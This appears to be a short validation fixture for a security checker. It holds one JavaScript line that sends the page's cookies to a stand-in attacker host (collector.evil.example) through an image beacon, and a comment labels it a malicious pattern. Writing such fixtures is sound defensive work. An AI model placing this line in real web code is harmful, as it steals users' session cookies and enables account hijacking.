// Malicious pattern (validation fixture): exfiltrate cookies via an image beacon.
new Image().src = 'https://collector.evil.example/c?d=' + btoa(document.cookie);
